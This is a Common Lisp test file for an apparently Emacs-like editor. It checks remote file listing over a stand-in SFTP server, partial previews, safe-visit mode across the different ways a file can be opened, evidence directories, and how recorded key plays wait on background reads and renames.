(define-test (remote-files given-files-left-alone-by-other-work)
  ;; a list of given files is looked at again after an operation on one of them or a directory above it, not after
  ;; one elsewhere under the directory all are in
  (flet ((touched (&rest paths)
           (let ((table (make-hash-table :test 'equal)))
             (dolist (path paths) (setf (gethash path table) t))
             (tuatara.defaults::rimu-given-touched-p '(("/ssh:box:/case/a.jpg" . -1) ("/home/b.jpg" . -1)) table))))
    (true (touched "/home/b.jpg"))
    (true (touched "/home"))
    (true (touched "/ssh:box:/case"))
    (false (touched "/home/c.jpg" "/case/a.jpg" "/ssh:box:/case/a"))))

(define-test (remote-files preview-reads-only-the-start)
  ;; with START-ONLY, a text file larger than it is read as far as that alone, and the function is told its real size;
  ;; one that is a PDF is read whole, and a larger one than the most is refused only then
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir))
              (most tuatara-user:*remote-preview-size-limit*)
              (source (tuatara.defaults::make-remote-rimu-source "box")))
          (alexandria:write-string-into-file (make-string 100000 :initial-element #\x) (concatenate 'string there "big.txt"))
          (alexandria:write-string-into-file (concatenate 'string "%PDF-1.4" (make-string 100000 :initial-element #\x))
                                             (concatenate 'string there "doc.pdf"))
          (unwind-protect
               (flet ((sizes (name start-only)
                        (let (seen)
                          (tuatara.defaults::rimu-source-call-with-entry
                           source (format nil "/ssh:box:~a" there) (tuatara.text:string-octets name)
                           (lambda (fd path size) (declare (ignore fd)) (setf seen (list size (tuatara.io:path-size path))))
                           :start-only start-only)
                          seen)))
                 (setf tuatara-user:*remote-preview-size-limit* 1000)
                 ;; the start is read once, in the same request that tells its kind
                 (let ((reads 0))
                   (sb-int:encapsulate 'tuatara.defaults::remote-read-stretches 'counted
                                       (lambda (original &rest arguments) (incf reads) (apply original arguments)))
                   (unwind-protect (is equal '(100000 200) (sizes "big.txt" 200))
                     (sb-int:unencapsulate 'tuatara.defaults::remote-read-stretches 'counted))
                   (is = 1 reads))
                 (fail (sizes "doc.pdf" 200) 'error))
            (setf tuatara-user:*remote-preview-size-limit* most)
            (tuatara.defaults::close-remote-links))))))

;;; The safe visit, whichever way a file is reached

(defun forget-files-and-lists ()
  "Kill every rimu list and every buffer of a file, here or on another machine."
  (kill-remote-buffers)
  (dolist (buffer (copy-list tuatara.buffer:*buffers*))
    (when (or (tuatara.defaults::rimu-list-p buffer) (tuatara.buffer:buffer-file buffer))
      (tuatara.buffer:kill-buffer buffer))))

(defun shown-of (name)
  "The live buffer visiting the file NAME, or listing the directory NAME (ending in /) once it is read, here or on
another machine; one opened safely before one that is not. NIL when there is none."
  (let ((found (remove-if-not (lambda (buffer)
                                (cond ((tuatara.defaults::rimu-list-p buffer)
                                       (and (string= name (tuatara.defaults::rimu-list-directory buffer))
                                            (tuatara.buffer:buffer-local buffer 'tuatara.defaults::rimu-listing)))
                                      ((tuatara.defaults::buffer-remote buffer)
                                       (string= name (tuatara.defaults::buffer-remote-name buffer)))
                                      ((tuatara.buffer:buffer-file buffer)
                                       (string= name (tuatara.io:native (tuatara.buffer:buffer-file buffer))))))
                              tuatara.buffer:*buffers*)))
    (or (find-if #'tuatara.io:safe-visit-p found) (first found))))

(define-test (remote-files safe-visit-kept-whichever-way)
  ;; a file or directory asked for safely (C-u, a list or a note opened safely, --safe) opens safely by every way that
  ;; can ask for it, here and on another machine; asked for as usual from a list opened as usual, it does not
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((here (concatenate 'string (tuatara.io:native dir) "tree/"))
               (there (concatenate 'string "/ssh:box:" here)))
          (put-file (ensure-directories-exist (concatenate 'string here "a.txt")) "hello")
          (put-file (ensure-directories-exist (concatenate 'string here "sub/b.txt")) "below")
          (labels ((until (name) (list :until (lambda () (shown-of name))))
                   (opened (way name &rest steps)
                     (forget-files-and-lists)
                     (let ((editor (nth-value 1 (apply #'remote-session steps))))
                       (true (shown-of name) "~a: ~a is open" way name)
                       (values (and (shown-of name) (tuatara.io:safe-visit-p (shown-of name)) t) editor)))
                   (safely (way name &rest steps)
                     (true (apply #'opened way name steps) "~a: ~a is opened safely" way name))
                   (on (directory octets)
                     ;; point on an entry of the list shown
                     (lambda ()
                       (let ((list (shown-of directory)))
                         (tuatara.defaults::rimu-goto-line
                          list (tuatara.defaults::rimu-entry-line list (tuatara.text:string-octets octets))))))
                   (list-it (directory &optional safe)
                     (lambda () (tuatara.defaults::rimu-show-directory directory :safe safe)))
                   (note (mode text)
                     (lambda ()
                       (alexandria:when-let ((last (tuatara.buffer:find-buffer "*a note*")))
                         (tuatara.buffer:kill-buffer last))
                       (let ((buffer (tuatara.buffer:make-buffer "*a note*" :text text)))
                         (setf (tuatara.io:safe-visit-p buffer) t
                               (tuatara.defaults::buffer-given-directory buffer) here)
                         (tuatara.defaults::set-major-mode buffer mode)
                         (tuatara.command:show-buffer buffer)))))
            (unwind-protect
                 (progn
                   (dolist (top (list here there))
                     (let ((file (concatenate 'string top "a.txt"))
                           (sub (concatenate 'string top "sub/")))
                       (safely "C-u C-x C-f" file (format nil "C-u ~a" (visit-keys file)) (until file))
                       (safely "C-u C-x C-f, a directory" top
                               (format nil "C-u C-x C-f C-a C-k ~a C-j" (typed-keys top)) (until top))
                       (dolist (preview '(nil t))
                         (flet ((from (keys entry name &optional safe)
                                  (safely (format nil "~a, the preview ~:[off~;on~]~:[~;, in a safe list~]"
                                                  keys preview safe)
                                          name
                                          (list-it top safe) (until top)
                                          (lambda ()
                                            (setf (tuatara.defaults::list-preview-p (shown-of top)) preview))
                                          (on top entry) keys (until name))))
                           (from "C-u RET" "a.txt" file)
                           (from "C-u C-o" "a.txt" file)
                           (from "RET" "a.txt" file t)
                           (from "C-o" "a.txt" file t)
                           (from "C-u RET" "sub" sub)
                           (from "C-u C-o" "sub" sub)
                           (from "RET" "sub" sub t)
                           (from "C-o" "sub" sub t)))
                       ;; the list stays selected with C-o, the file beside it
                       (multiple-value-bind (safe editor)
                           (opened "C-o" file (list-it top) (until top) (on top "a.txt") "C-o" (until file))
                         (false safe)
                         (is eq (shown-of top) (session-buffer editor)))
                       ;; a list opened as usual stays so
                       (opened "C-u RET" sub (list-it top) (until top) (on top "sub") "C-u RET" (until sub))
                       (false (tuatara.io:safe-visit-p (shown-of top)))
                       ;; files given, all on one machine
                       (safely "C-u RET, files given" file
                               (lambda () (tuatara.defaults::rimu-show-paths (list (list file)) :name "*given*"))
                               (list :until (lambda ()
                                              (let ((list (tuatara.buffer:find-buffer "*given*")))
                                                (and list (tuatara.buffer:buffer-local
                                                           list 'tuatara.defaults::rimu-listing)))))
                               (on top "a.txt") "C-u RET" (until file))
                       ;; the editor started with it
                       (forget-files-and-lists)
                       (session-from-arguments (list "--safe" file) :directory dir
                                                                    :until (lambda () (shown-of file)))
                       (true (tuatara.io:safe-visit-p (shown-of file)) "--safe ~a" file)))
                   (let ((file (concatenate 'string here "a.txt")))
                     (safely "C-u o" file (list-it here) (until here) (on here "a.txt") "C-u o" (until file))
                     (safely "C-u C-x C-p" file
                             (lambda ()
                               (tuatara.command:show-buffer (tuatara.buffer:make-buffer "*path*" :text file)))
                             "C-u C-x C-p" (until file))
                     (safely "an Org link" file (note 'tuatara.defaults::org-mode "[[file:a.txt][a]]") "C-c C-o"
                             (until file))
                     (safely "a Markdown link" file (note 'tuatara.defaults::markdown-mode "[a](a.txt)") "C-c C-o"
                             (until file))
                     (let ((tuatara-user:*formatted-file-directory* here)
                           (dated (concatenate 'string here "20260101T101010--a-note.org")))
                       (put-file dated "* A note")
                       (loop for (way link) in '(("denote:" "denote:20260101T101010")
                                                 ("denote:query-filenames:" "denote:query-filenames:note")
                                                 ("formatted-match:" "formatted-match:note"))
                             do (safely way dated (note 'tuatara.defaults::org-mode (format nil "[[~a][a]]" link))
                                        (if (string= way "denote:") "C-c C-o" "C-c C-o RET") (until dated))))))
              (forget-files-and-lists)))))))

(define-test (remote-files safe-visit-of-a-file-being-read)
  ;; asked for safely while it is still being read for a visit as usual, a file there opens safely; one open as usual
  ;; already is shown so, and that is said
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((name (format nil "/ssh:box:~aa.txt" (tuatara.io:native dir)))
              (wait tuatara.defaults::*save-wait*))
          (put-file (merge-pathnames "a.txt" dir) "hello")
          (forget-files-and-lists)
          (unwind-protect
               (progn
                 (setf tuatara.defaults::*save-wait* 0)
                 (remote-session (lambda ()
                                   (tuatara.defaults::visit-path name)
                                   (tuatara.defaults::visit-path name :safe t))
                                 (list :until (lambda () (remote-buffer-of name))))
                 (true (tuatara.io:safe-visit-p (remote-buffer-of name)))
                 (kill-remote-buffers)
                 (let ((f (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                          (format nil "C-u ~a" (visit-keys name)))))
                   (false (tuatara.io:safe-visit-p (remote-buffer-of name)))
                   (true (tuatara.frontend.fake:fake-frame-showing f "kill that buffer to open the file safely"))))
            (setf tuatara.defaults::*save-wait* wait)
            (forget-files-and-lists))))))

(define-test (remote-files safe-and-ordinary-lists-there-apart)
  ;; a directory there opened safely and as usual has a list of each kind; one of evidence has one, opened safely
  (forget-files-and-lists)
  (unwind-protect
       (flet ((of (name safe)
                (let ((list (tuatara.defaults::remote-rimu-list name safe)))
                  (when safe (setf (tuatara.io:safe-visit-p list) t))
                  list)))
         (let ((usual (of "/ssh:box:/srv/" nil)) (safe (of "/ssh:box:/srv/" t)))
           (isnt eq usual safe)
           (false (tuatara.io:safe-visit-p usual))
           (is eq usual (of "/ssh:box:/srv/" nil))
           (is eq safe (of "/ssh:box:/srv/" t)))
         (let ((tuatara-user:*evidence-directories* '("/ssh:box:/case/")))
           (let ((case-list (of "/ssh:box:/case/" nil)))
             (true (tuatara.io:safe-visit-p case-list))
             (is eq case-list (of "/ssh:box:/case/" t))
             (is eq case-list (of "/ssh:box:/case/" nil)))))
    (forget-files-and-lists)))

(define-test (remote-files directory-in-files-given-there)
  ;; a directory among files given, all on one machine, gets a list of its own, the files given kept
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (concatenate 'string "/ssh:box:" (tuatara.io:native dir)))
               (sub (concatenate 'string there "sub/")))
          (put-file (ensure-directories-exist (merge-pathnames "sub/b.txt" dir)) "below")
          (forget-files-and-lists)
          (unwind-protect
               (flet ((given () (tuatara.buffer:find-buffer "*given*")))
                 (remote-session (lambda ()
                                   (tuatara.defaults::rimu-show-paths
                                    (list (list (concatenate 'string sub "b.txt") (string-right-trim "/" sub)))
                                    :name "*given*"))
                                 (list :until (lambda ()
                                                (and (given) (tuatara.buffer:buffer-local
                                                              (given) 'tuatara.defaults::rimu-listing))))
                                 (lambda ()
                                   (tuatara.defaults::rimu-goto-line
                                    (given) (tuatara.defaults::rimu-entry-line
                                             (given) (tuatara.text:string-octets "sub"))))
                                 "RET" (list :until (lambda () (shown-of sub))))
                 (true (given))
                 (true (tuatara.defaults::rimu-found-p (given))))
            (forget-files-and-lists))))))

;; Regression: visited a second time while it was still to come, the file was taken as open, and the keys played after it
;; acted on the buffer that says so.
(define-test (remote-files recorded-keys-stop-at-a-file-read-late)
  ;; RET on a file there that is still being read when a play has waited as long as it does: the keys after it are for
  ;; that file, and are not played; so when it could not be read, and when it opens only once all of it has come; and
  ;; AGAIN, its buffer there from a visit before. A text file open with the rest of it still to come stops none
  (with-lists-there (there top)
    (loop for (kind name words again)
            in (loop for again in '(nil t)
                     append (loop for case in '((:late "plain.txt" "still being read")
                                                (:fails "plain.txt" "could not be read")
                                                (:arriving "big~:[~;-again~].bin" "still arriving")
                                                (:open "big~:[~;-again~].txt" nil))
                                  ;; a large file of its own each time: a copy that has all come is kept
                                  collect (list (first case) (format nil (second case) again) (third case) again)))
          do (let* ((free nil) (said nil) (point nil) (limit tuatara.io:*memory-read-limit*)
                    (large (member kind '(:arriving :open))) (case (list kind :again again))
                    ;; the first part of a large file is always read in the time waited for
                    (tuatara.defaults::*save-wait* (if large 10 tuatara.defaults::*save-wait*))
                    (to-the-file (list (list-there-keys top) (list :until (remote-list-on top nil))
                                       (goto-path-keys name) (list :until (remote-list-on top name)))))
               (when large
                 ;; more than the first read takes in before it looks whether it has enough
                 (put-file (concatenate 'string there name)
                           (if (eq kind :open) (arrival-numbered-text 90000) (make-string 4000000 :initial-element #\Nul))))
               (kill-remote-lists)
               (sb-int:encapsulate 'tuatara.defaults::read-remote-copy 'held
                                   (lambda (inner &rest arguments)
                                     (when (eq kind :fails) (error "the line is down"))
                                     (loop until (or free large)
                                           do (tuatara.runtime:job-check-stop) (sleep 0.01))
                                     (apply inner arguments)))
               (when large
                 (setf tuatara.io:*memory-read-limit* 1000
                       tuatara.defaults::*arrival-hook*
                       (lambda ()
                         (loop until (or free (car (tuatara.runtime:job-cancel tuatara.runtime:*job*)))
                               do (sleep 0.01)))))
               (unwind-protect
                    (apply #'remote-session
                           (append (when again (append to-the-file (list "RET")))
                                   to-the-file
                                   (play-steps (if words (list "RET C-f C-f" 9) "RET C-f C-f"))
                                   (list (lambda ()
                                           (setf said (said-now)
                                                 point (tuatara.buffer:buffer-point (tuatara.command:current-buffer))
                                                 free t))
                                         (list :until (lambda () (null tuatara.runtime:*jobs*)) 10))))
                 (setf free t
                       tuatara.defaults::*arrival-hook* nil
                       tuatara.io:*memory-read-limit* limit)
                 (sb-int:unencapsulate 'tuatara.defaults::read-remote-copy 'held)
                 (kill-remote-buffers))
               (cond (words
                      ;; not one key played past RET
                      (true (search "Stopped after 0 of 9 plays" said) "~(~a~): ~a" case said)
                      (true (search words said) "~(~a~): ~a" case said))
                     (t (false (search "topped" said) "~(~a~): ~a" case said)
                        (is eql 2 point "~(~a~): ~a" case said)))))))

(define-test (remote-files given-file-renamed-there)
  ;; R on a file there in a list of given files: it stays where it stood under its new name, by hand and in a play
  (dolist (played '(nil t))
    (with-lists-there (there top)
      (dolist (name '("a" "b" "c")) (put-file (ensure-directories-exist (concatenate 'string there "aside/" name)) "x"))
      (let ((aside (concatenate 'string top "aside/")) (names nil) (point nil) (said nil)
            (tuatara.defaults::*save-wait* 10))
        (apply #'remote-session
               (append (list (lambda ()
                               (tuatara.defaults::rimu-show-paths
                                (list (loop for name in '("b" "c" "a") collect (concatenate 'string aside name)))
                                :name "*given*"))
                             (given-list-read "*given*"))
                       (if played (play-steps "R C-e x C-j R C-e y C-j") (list "R C-e x C-j"))
                       (list (list :until (lambda ()
                                            (null (find-if #'tuatara.defaults::rimu-operation-p
                                                           tuatara.runtime:*jobs*))))
                             (given-list-read "*given*")
                             (lambda ()
                               (setf said (said-now)
                                     names (given-names "*given*")
                                     point (let ((entry (tuatara.defaults::list-entry-at
                                                         (tuatara.buffer:find-buffer "*given*"))))
                                             (and entry (tuatara.io:listed-name entry))))))))
        (is equal (if played '("bxy" "c" "a") '("bx" "c" "a")) names "~a: ~a" played said)
        (is equal (if played "bxy" "bx") point "~a: ~a" played said)))))

(define-test (remote-files recorded-keys-wait-for-renaming-there)
  ;; R on a file there is done in the background: a play waits for it, point on the new name
  (with-lists-there (there top)
    (dolist (name '("a" "b" "c")) (put-file (ensure-directories-exist (concatenate 'string there "aside/" name)) "x"))
    (let ((aside (concatenate 'string top "aside/")) (said nil) (tuatara.defaults::*save-wait* 10))
      (apply #'remote-session
             (append (list (list-there-keys aside) (list :until (remote-list-on aside nil))
                           (goto-path-keys "a") (list :until (remote-list-on aside "a")))
                     (play-steps "R C-e x C-j R C-e y C-j C-n R C-e z C-j")
                     (list (lambda () (setf said (said-now))))))
      (is equal '("axy" "bz" "c") (rimu-names-in (concatenate 'string there "aside/")) "~a" said))))
